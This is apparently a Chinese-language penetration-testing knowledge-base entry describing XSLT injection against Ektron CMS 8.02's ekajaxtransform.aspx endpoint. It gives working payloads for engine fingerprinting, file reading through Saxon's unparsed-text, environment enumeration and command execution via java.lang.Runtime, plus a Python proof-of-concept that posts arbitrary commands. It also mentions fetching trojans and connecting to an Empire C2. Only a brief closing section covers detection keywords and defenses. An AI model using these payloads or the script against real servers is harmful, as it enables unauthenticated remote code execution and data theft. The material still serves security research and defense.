---
id: web-generic-xslt-injection-saxon-parser-enum-rce
title: XSLT 注入枚举解析器链：MS XSLT 的 msxsl:script 被 EnableScript=False 拦下时改走同应用的 Saxon，经 unparsed-text 读文件、clitype 环境函数枚举与 java:java.lang.Runtime 扩展执行命令 Getshell
type: scenario
domain: web
path: web/generic
technique: xslt-injection-saxon-parser-enum-rce
tags:
- xslt
- xml
- injection
- saxon
- msxsl
- java
- rce
- file-read
- web
cve: []
severity: critical
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1276
  verified_at: '2026-12-14T22:56:33+08:00'
  notes: 已对照原文及唯一图片（Metasploit msxsl:script C# 载荷，写临时 exe 并 Process.Start）核对：ekajaxtransform.aspx 转换端点（POST xslt 参数）、MS XSLT 枚举 Version 1/Microsoft、msxsl:script 被 EnableScript=False 禁用报错、Saxon 2.0 枚举 SAXON from Saxonica、unparsed-text 读 hosts 与 clitype:System.Environment/OperatingSystem 枚举、必须声明 xmlns:java=http://saxon.sf.net/java-type 后 Runtime:exec(Runtime:getRuntime(),...) 执行命令、Python httplib 利用脚本均与原文一致；原文未给受影响版本区间（Ektron CMS 8.02 为测试目标版本），未设 affected_versions；MSVR12-016 无 CVE 编号，cve 留空；frontmatter 无 sources/source_url；未验证点：未实机复现。
url: /docs/web/generic/web-generic-xslt-injection-saxon-parser-enum-rce/
draft: false
kb_aliases:
- XSLT 注入
- Saxon 命令执行
- msxsl:script C# 执行
- unparsed-text 读文件
- java:java.lang.Runtime 扩展
- ekajaxtransform.aspx
- XSLT Getshell
---

## 一句话结论

Web 应用把用户输入的 XSLT 样式表交给解析器转换（如 `POST /WorkArea/ContentDesigner/ekajaxtransform.aspx` 的 `xslt` 参数）时，先用 `system-property('xsl:version'/'xsl:vendor')` 枚举引擎：若 Microsoft XSLT 1.0 的 `msxsl:script`（内嵌 C#/VB）返回"已禁止使用脚本"（`XsltSettings.EnableScript=false`），不要只押这一条路——同一应用常附带多个解析器（本例 Ektron CMS 8.02 的 Saxon），Saxon 2.0 可正常解析用户输入，并支持 `unparsed-text()` 读任意文件、`clitype:` 命名空间调用 .NET 静态方法（当前目录/用户名/域名）、以及声明 `xmlns:java="http://saxon.sf.net/java-type"` 后经 `Runtime:exec(Runtime:getRuntime(),'cmd.exe /C ...')` 直接执行命令，最终 Getshell。

## 原理

- **XSLT 注入的入口**：应用接受用户提供的完整样式表文本（表单参数 `xslt=`），而非只接受数据 XML。样式表里可以定义模板、调用扩展函数，XSLT 处理器按表达式求值——用户因此能控制处理器的行为，能力取决于引擎开放的扩展面。
- **解析器指纹**：`system-property('xsl:version')`、`system-property('xsl:vendor')`、`system-property('xsl:vendor-url')` 会回显引擎版本与厂商。MS XSLT 1.0 返回 `Microsoft`，Saxon 2.0 返回 `SAXON 9.x.x.x from Saxonica`。由此决定后续 payload 语法（1.0 与 2.0 的函数集不同）。
- **MS 解析器的限制**：.NET `XslCompiledTransform` 支持 `msxsl:script` 元素内嵌 C#/VB 代码（`implements-prefix` 绑定命名空间后在表达式中调用），但该能力受 `XsltSettings.EnableScript` 控制。目标返回"已禁止使用脚本。可以通过 XsltSettings.EnableScript 属性激活"，说明脚本功能被显式关闭——Metasploit 一类模块的 msxsl:script 载荷因此失效，但这只证明"当前引擎禁脚本"，不代表应用没有别的转换入口。
- **Saxon 的扩展面**：Saxon 实现 XPath 2.0，`unparsed-text('file:///...')` 可读取本地文件或远程 URL（文件读取/SSRF 原语）；`clitype:System.Environment` 等 `clitype:` 命名空间把 XPath 前缀映射到 .NET 静态类型，直接调用 `CurrentDirectory()`、`UserName()`、`UserDomainName()` 枚举环境。
- **Saxon 的命令执行条件**：Saxon 对 Java 类型的访问需要把前缀显式映射到命名空间 `http://saxon.sf.net/java-type`（`xmlns:java="http://saxon.sf.net/java-type"`），之后 `xmlns:Runtime="java:java.lang.Runtime"` 才能解析到 `java.lang.Runtime` 外部对象并调用 `Runtime:getRuntime()`/`Runtime:exec(...)`。缺少 `java:` 命名空间声明时处理器找不到外部对象或脚本，payload 报错——这是该链最后一个关键点。
- 整个链条的逻辑：注入入口不变，换一个"没关扩展函数"的解析器；解析器能读文件就能泄露配置/凭据，能调用运行时就能命令执行，与 msxsl 是否被禁用无关。

## 触发条件

- 目标存在接收用户可控 XSLT 并执行转换的接口（如 `ekajaxtransform.aspx` 一类 AJAX 转换端点），参数直接作为样式表解析。
- 应用部署了支持扩展函数的 XSLT 引擎（Saxon 等），且未禁用外部函数/文件读取；MS 引擎分支可能已禁用 `msxsl:script`，但同一应用仍开放其它引擎入口。
- 可先向接口回显 `system-property` 结果以枚举引擎；无需登录（本例转换端点即可直接 POST）。
- Saxon 运行账户对目标文件/命令有权限（读普通文件、执行 cmd/powershell）。

## 利用步骤

1. 目录扫描/前端 JS 识别应用与转换端点（本例为 Ektron CMS 8.02 的 `/WorkArea/ContentDesigner/ekajaxtransform.aspx`）。
2. 用基础样式表枚举引擎：

```
xslt=<?xml version="1.0" encoding="ISO-8859-1"?>
<xsl:stylesheet version="1.0" xmlns:xsl="http://www.w3.org/1999/XSL/Transform">
<xsl:template match="/"><html><body>
Version: <xsl:value-of select="system-property('xsl:version')" />
Vendor: <xsl:value-of select="system-property('xsl:vendor')" />
Vendor URL: <xsl:value-of select="system-property('xsl:vendor-url')" />
</body></html></xsl:template></xsl:stylesheet>
```

3. 若为 MS 引擎且 `msxsl:script` 返回"已禁止使用脚本"，别停：换启用 Saxon 的入口再枚举，得到 `Version: 2.0 / Vendor: SAXON ... from Saxonica`。
4. 用 Saxon 扩展读文件与列环境（确认可读权限）：

```
xslt=<xsl:transform version="2.0" xmlns:xsl="http://www.w3.org/1999/XSL/Transform" xmlns:saxon="http://saxon.sf.net/">
<xsl:output method="text"/><xsl:template match="/">
<out xmlns:env="clitype:System.Environment" xmlns:os="clitype:System.OperatingSystem">
<xsl:value-of select="unparsed-text('file:///C:/Windows/System32/drivers/etc/hosts')"/>
<xsl:value-of select="env:CurrentDirectory()"/>
<xsl:value-of select="env:UserName()"/>
<xsl:value-of select="env:UserDomainName()"/>
</out></xsl:template></xsl:transform>
```

5. 声明 java 命名空间后执行命令：

```
xslt=<?xml version="1.0"?>
<xsl:stylesheet version="2.0" xmlns:xsl="http://www.w3.org/1999/XSL/Transform" xmlns:java="http://saxon.sf.net/java-type">
<xsl:template match="/">
<xsl:value-of select="Runtime:exec(Runtime:getRuntime(),'cmd.exe /C ping IP')" xmlns:Runtime="java:java.lang.Runtime"/>
</xsl:template>
</xsl:stylesheet>
```

6. 命令改为下载/执行木马或直接连 C2（本例最终接入 Empire 框架），完成 Getshell。

## PoC

```python
# 最小化利用脚本（按原文改造，兼容 Python2 httplib 语义）
import httplib

target, port = "TARGET", "80"           # 目标地址与端口
process = "cmd.exe"                     # 或 powershell.exe
command = "ping 127.0.0.1"              # 任意命令

payload = """xslt=<?xml version="1.0"?>
<xsl:stylesheet version="2.0"
 xmlns:xsl="http://www.w3.org/1999/XSL/Transform"
 xmlns:java="http://saxon.sf.net/java-type">
<xsl:template match="/">
<xsl:value-of select="Runtime:exec(Runtime:getRuntime(),'%s /C %s')"
 xmlns:Runtime="java:java.lang.Runtime"/>
</xsl:template>
</xsl:stylesheet>""" % (process, command)

conn = httplib.HTTPConnection(target, port)
conn.request("POST", "/WorkArea/ContentDesigner/ekajaxtransform.aspx", payload,
             {"Content-Type": "application/x-www-form-urlencoded; charset=UTF-8"})
resp = conn.getresponse()
print(resp.status, resp.read())
conn.close()
```

## 变体与关联

- MS 引擎未被禁用脚本时，`msxsl:script language="C#" implements-prefix="user"` 内嵌 C# 即可写文件/起进程（Metasploit 模块采用的就是这条路径），无需 Saxon。
- 其它引擎的 Java 扩展：Xalan 可直接用 `xmlns:Runtime="java:java.lang.Runtime"` 执行 `Runtime:exec`；Saxon 则必须额外声明 `xmlns:java="http://saxon.sf.net/java-type"`，这是两者 payload 的关键差异。
- `unparsed-text()` 也接受 http(s) URL，可将 XSLT 注入当作 SSRF 原语探测内网；配合 `doc()`/`document()` 还能加载外部 XML。
- 与 XXE 的区别：XSLT 注入控制的是"转换程序"而不是 XML 数据，利用面是引擎的扩展函数（读文件、反射调 .NET/Java 类），不依赖 DTD/外部实体解析。

## 检测与防御

- 检测：请求体/参数中出现 `msxsl:script`、`unparsed-text(`、`clitype:`、`java:java.lang.Runtime`、`system-property('xsl:vendor` 等 XSLT 注入特征；转换接口响应中出现引擎版本/厂商回显。
- 防御：不要接受用户提供的完整样式表，样式表应服务端固定、只接受数据；必须动态转换时禁用扩展能力（.NET `XsltSettings.Default`/`EnableScript=false`/`EnableDocumentFunction=false`，Saxon 关闭外部函数与 `unparsed-text`）、限制解析器文件与网络访问、以最小权限账户运行。
- 边界：禁用某一个解析器的脚本不等于消除 XSLT 注入面——同一应用暴露的其它转换入口/引擎都需要同样收紧。
